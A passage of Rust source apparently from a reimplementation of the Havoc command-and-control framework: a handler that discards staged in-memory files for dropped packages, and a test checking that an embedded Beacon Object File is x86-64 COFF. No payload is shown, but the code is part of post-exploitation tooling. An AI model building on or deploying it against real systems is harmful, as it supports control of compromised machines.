    }

    // Discard any partially-staged mem-file keyed by this request ID.
    if mem_files.remove(&request_id).is_some() {
        info!(request_id, "removed in-flight mem-file after package drop");
    }

    // No response — the original Havoc handler deliberately does not call
    // RequestCompleted, because multiple dropped-package callbacks can arrive
    // for a single request.
    DispatchResult::Ignore
}

#[cfg(all(test, windows))]
mod fs_bof_tests {
    use super::FS_BOF_OBJECT;

    /// COFF 头：机种必须是 x86-64（0x8664），节数不能为 0。
    ///
    /// 防的是误提交 ELF / PE 可执行文件或空文件；重新生成请用
    /// `bofs/build-bof.ps1`。
    #[test]
    fn fs_bof_is_x64_coff() {
        assert!(FS_BOF_OBJECT.len() > 20, "BOF 目标文件过短");
        let machine = u16::from_le_bytes([FS_BOF_OBJECT[0], FS_BOF_OBJECT[1]]);
        let sections = u16::from_le_bytes([FS_BOF_OBJECT[2], FS_BOF_OBJECT[3]]);
        assert_eq!(machine, 0x8664, "BOF 必须是 x86-64 COFF");
        assert!(sections > 0, "BOF 至少要有一个节");
    }
}
